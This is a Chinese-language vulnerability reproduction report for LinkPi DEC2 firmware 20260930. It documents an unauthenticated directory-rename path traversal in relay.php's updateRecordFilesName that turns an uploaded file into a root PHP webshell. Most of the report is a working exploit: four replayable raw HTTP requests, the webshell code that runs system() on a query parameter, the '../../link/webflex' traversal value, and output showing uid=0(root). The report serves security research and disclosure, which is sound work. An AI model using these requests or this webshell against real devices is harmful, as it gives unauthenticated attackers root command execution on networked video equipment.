# VULN-relay-updaterecordfilesname-traversal-rce —— LinkPi DEC2 20260930 `relay.php` `Root::updateRecordFilesName` 目录重命名穿越（U 盘目录移到 webroot → PHP webshell，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi DEC2（SigmaStar SS626V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:02c42169faee0cf14dd217db666db8f2e8b6b6e2dcc14e35d446c5c828aba6b0`）
- 组件：`/link/webflex/link/ctx/root.php` `Root::updateRecordFilesName()`（+ `createStorageFolder`、`uploadStorage.php` 辅助）
- 根因：
  - `Root::updateRecordFilesName()` 对 `newName` 未做 `resolveUsbPath()` 校验（`Root` 里唯一漏掉的方法），直接 `rename()` `/root/usb/<old>` → `/link/` 下的相对路径，`../../link/webflex/<x>` 可把 U 盘目录搬进 webroot。
  - `createStorageFolder` + `uploadStorage.php` 能把任意内容（含 PHP）放到 `/root/usb/<dir>/x.php`（该目录不在 webroot，不可执行）；之后被 rename 到 webflex 即执行。
- 触发：三步未认证：`POST /link/relay.php root/createStorageFolder` + `POST /link/upd/uploadStorage.php` 传 `x.php` → `POST /link/relay.php root/updateRecordFilesName` `newName=../../link/webflex/upr_<x>` → `GET /upr_<x>/x.php?c=id`。
- 可观察现象（实测）：
  - 对照：`/upr_<x>/x.php` 触发前 404；`/usb/upr_<x>/x.php` 404（不可执行）。
  - rename 返回 `重命名成功`；`GET /upr_afca981e/x.php?c=id` 返回 `UPREN_RV-...|REMOTE=192.168.65.1|uid=0(root)`。
  - `/usb/` 列表不再含该目录（已移出 /root/usb）。
- 证据：`evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`（102 帧，sha256 `ead6a0fcc482f5d7796629d66019639ba1d938f87832f391648ae70adf0de161`）、`poc/VULN-relay-updaterecordfilesname-traversal-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。`/root/usb` 目录存在（镜像内存在，出厂即 `/files/`、`/usb/` 的 alias 目标；无 U 盘时 `is_dir('/root/usb')` 仍为真）。触发条件：能访问 Web 端口 80。
- 不需要会话、Digest 或任何凭据。
- 根因独立性：CVE-2026-155911 是 `delResFile` 的 `exec('rm ...')` 命令注入；`VULN-relay-saveconfigfile-filewrite-rce` 是 `saveConfigFile` 任意文件直写；`VULN-uploadres-traversal-rce` 是上传接口的路径穿越；本条是 `updateRecordFilesName` 的目录 rename 穿越（非写文件、非 exec）。
- 辅助步骤 `createStorageFolder`/`uploadStorage.php` 本身不越界（`uploadStorage` 拒绝 `..`、`/usb/*.php` 不执行）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-dec2-20260930.zip`（223,038,475 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS626/rootfs/rootfs-dec2-20260930.zip`；
  需经代理下载）
  - zip sha256：`41dff0f6df8babbb1bc5496e0eb0726ddb6238a581df506d90f3d18abdcf144f`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    3765 chunks，485,884,056 字节）sha256：`456b1eefb89f55c83375412e3d673191291a3ca053b14c7fc4526833764c8122`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB / 1,048,576,000 字节，
    sha256 `e0b7d626cf2b78b95e4d623a7b6632955ad7a22b83de32dcfef1a5b60595628c`）→ `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。macOS 上 debugfs rdump 对 `var/run/crond.reboot`（ext4 里 mode 000）报 xattr 权限错误，
    该运行时空标记文件 `chmod 644` 后进镜像（唯一的 rootfs 树权限改动，非厂商二进制/配置）。
  - Web 文件核对：`/link/webflex`（499 个文件）与同批 ENC2V2（SS528V100）20260930、ENC4S 20260930 逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/usr/nginx/conf` 的共享文件与 ENC2V2（SS528V100）逐字节一致（DEC2 少 ENC2V2 才有的厂商残留
    `.nginx_dev.conf.swp` 与两个 `.default` 副本）。`/link/shell` 与 ENC2V2（SS528V100）几乎一致，
    差异为：DEC2 无 `cron.sh`、无 `.fusb.sh.swp`，`init/chip.sh` 换成 SS626V100 的初始化序列
    （`./load626v100 -i` 与 DEC2 的 bspmm）。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-dec2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:02c42169faee0cf14dd217db666db8f2e8b6b6e2dcc14e35d446c5c828aba6b0`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64，动态链接**（glibc **2.31**，
    `/lib/ld-linux-aarch64.so.1`）。厂商 nginx / php-fpm / NetManager / Monitor 都是动态链接的 aarch64 二进制，
    在 arm64 宿主内核上**直接原生运行**（无需 qemu-aarch64-static；镜像里仍带了 qemu-aarch64-static 作为
    entry.sh 的回退路径，本机未触发）。这与同批 ENC2V2（SS528V100）的静态自解包二进制必须走 qemu 不同，
    也因此 nginx 进程 `comm` 是 `nginx`（不是 qemu-*-static）。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP **7.3.29**，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与其他 LinkPi 20260930 固件的差异**（迁移对照用，对比同批 ENC2V2 SS528V100 与 ENC1）：
  1. 芯片 **SigmaStar SS626V100**（本批首个该芯片机型；ENC2V2 SS528V100 / ENC4S SS524V100 为同家族其它芯片），
     **ARM aarch64**（glibc 2.31）；
  2. `/link/webflex`（499 个文件）与 `/usr/nginx/conf` 的共享文件与同批 ENC2V2（SS528V100）逐字节一致
     → Web 层根因原样存在；
  3. **BusyBox v1.32.1**（2024-01-29 11:27:06 CST，md5 `e4381e960900d8661b575b79f58bb9f6`；ENC2V2 为 v1.31.1）；
  4. **PHP 7.3.29**（ENC2V2 为 8.0.28）→ `VULN-lph-login-typejuggling-auth-bypass` 在此版本上仍可达（见该条报告）；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS626V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PTZ、PortCtrl、Scriptor、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）——比 ENC2V2 少 TFT、gdb；
  7. `/etc/group`：`root::0:`、`audio:x:0:audio`（两个条目的 gid 都是 0）→ 厂商 `/bin/busybox id`
     输出 `uid=0(root) gid=0(root) groups=0(root)`，而实验室用的静态 `/hostbin/busybox id` 解析出
     `uid=0(root) gid=0(audio) groups=0(audio)`（同机两种解析并存；gid 都是 0）；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`DEC2`，model=`DEC2`，chip=`SS626V100`，`gpio.type`=sysfs、`gpio.name`=`gpio1_2`、
     `gpio.mux`=`bspmm 0x0102F0028 0x1210`、`gpio.index`=`10`；`interfaceV` 为空（解码器，无视频采集输入）；
     capability 声明 `decode.channels=32`、`maxInput=4K30`、`maxOutput=4K60`。
- **与真实设备的差异**：设备内核/驱动/视频解码未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_dec2_20260930 linkpi-dec2:20260930
PORT=$(docker port linkpi_dec2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-updaterecordfilesname-traversal-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-updaterecordfilesname-traversal-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /upr_afca981e/x.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 57 | `GET /usb/upr_afca981e/x.php?c=id` | 404 |  |
| 70 | `POST /link/relay.php` | 200 |  |
| 83 | `GET /upr_afca981e/x.php?c=id` | 200 |  |
| 95 | `GET /usb/` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-13f0c23a1c7cf9ed4da9a5a1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=4591216186dc5e10da6e52957ecd2e76; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /upr_<hex>/x.php` → 404

```http
GET /upr_afca981e/x.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-13f0c23a1c7cf9ed4da9a5a1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：`POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-13f0c23a1c7cf9ed4da9a5a1
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "upr_afca981e"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=c75d572d3da439b14cb2db2e2ba6f865; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：上传：未认证 `POST /link/upd/uploadStorage.php`（multipart，写 `x.php` 到该目录）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 435
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----lptrave4c8bbbcfbe6479b8e4911c7a6820ce0
X-Repro-Nonce: RV-13f0c23a1c7cf9ed4da9a5a1
Connection: close

------lptrave4c8bbbcfbe6479b8e4911c7a6820ce0
Content-Disposition: form-data; name="path"

upr_afca981e
------lptrave4c8bbbcfbe6479b8e4911c7a6820ce0
Content-Disposition: form-data; name="file"; filename="x.php"
Content-Type: application/octet-stream

<?php echo "UPREN_RV_13f0c23a1c7cf9ed4da9a5a1_afca981e|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; system($_GET["c"] ?? "id"); ?>
------lptrave4c8bbbcfbe6479b8e4911c7a6820ce0--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=e5c0a6ffb64adac94f79625f7c25d303; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 5 步：路径穿越重命名：`POST /link/relay.php` → `root/updateRecordFilesName`，`newName=../../link/webflex/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 121
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-13f0c23a1c7cf9ed4da9a5a1
Connection: close

{"url": "root/updateRecordFilesName", "data": {"lastName": "upr_afca981e", "newName": "../../link/webflex/upr_afca981e"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=cefaee3dfdde8c991ebc4ba15e761851; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /upr_<hex>/x.php?c=id` → 200，`uid=0(root)`

```http
GET /upr_afca981e/x.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-13f0c23a1c7cf9ed4da9a5a1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPREN_RV_13f0c23a1c7cf9ed4da9a5a1_afca981e|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

### 第 7 步：`GET /usb/` → 200（目录已不在了：被移入 webflex）

```http
GET /usb/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-13f0c23a1c7cf9ed4da9a5a1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
]
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`：**102 帧**；sha256 `ead6a0fcc482f5d7796629d66019639ba1d938f87832f391648ae70adf0de161`
- nonce：`RV-13f0c23a1c7cf9ed4da9a5a1`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57978`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /upr_afca981e/x.php is 404 before trigger: HTTP 404 body='File not found.'` |
| PASS | `setup: createStorageFolder + uploadStorage.php place /root/usb/upr_afca981e/x.php: mkdir HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "创建成功"' ; upload HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "上传成功"'` |
| PASS | `control: GET /usb/upr_afca981e/x.php -> 404 (not executable before the move): HTTP 404 body='File not found.'` |
| PASS | `trigger: POST /link/relay.php root/updateRecordFilesName newName='../../link/webflex/upr_afca981e' -> 重命名成功: HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /upr_afca981e/x.php?c=id runs as root and echoes run marker: HTTP 200 body='UPREN_RV_13f0c23a1c7cf9ed4da9a5a1_afca981e/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: non-loopback client address (PHP REMOTE_ADDR via webshell): REMOTE_ADDR='192.168.65.1'` |
| PASS | `verify: /usb/ no longer lists upr_afca981e (directory moved out of /root/usb): HTTP 200 /usb/ body='[\r\n]'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机有 U 盘/多分区时的挂载点差异。
- `newName` 落在 `/root/usb` 外但非 webroot 的其它后果（如移动 `/link/config` → DoS）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-updaterecordfilesname-traversal-rce.md`
